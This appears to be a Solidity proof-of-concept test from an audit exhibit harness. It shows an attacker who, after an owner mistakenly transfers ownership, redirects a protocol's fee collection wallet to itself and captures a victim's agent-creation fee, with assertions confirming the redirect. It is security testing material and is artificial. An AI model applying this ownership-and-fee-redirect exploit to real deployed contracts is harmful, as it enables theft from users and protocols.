// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9108_L10b2_r3 is ExhibitHarness {
    address constant LEGIT_FEE = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    address constant ATTACKER = address(0xA77AC4E5);
    address constant VICTIM = address(0xB0B);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(LEGIT_FEE);

        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);
        _impact("cond_admin_action", 1);
        _impact("fee_redirected", 100e18);

        _victim(VICTIM);
        _victim(LEGIT_FEE);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _setup();

        // Owner mistakenly transfers ownership to attacker-controlled fresh wallet.
        blueprint.transferOwnership(ATTACKER);

        // Attacker, now owner, redirects fee collection wallet to self.
        vm.prank(ATTACKER);
        blueprint.setFeeCollectionWalletAddress(ATTACKER);

        // Victim creates an agent; the fee now flows to the attacker instead of the legit fee wallet.
        bytes32 pid = keccak256("proj");
        vm.prank(VICTIM);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken));

        // Harm: attacker captured the protocol fee, legit fee wallet received nothing.
        assertEq(mockToken.balanceOf(ATTACKER), 100e18, "attacker did not capture fee");
        assertEq(mockToken.balanceOf(LEGIT_FEE), 0, "legit fee wallet should have been drained");
    }
}

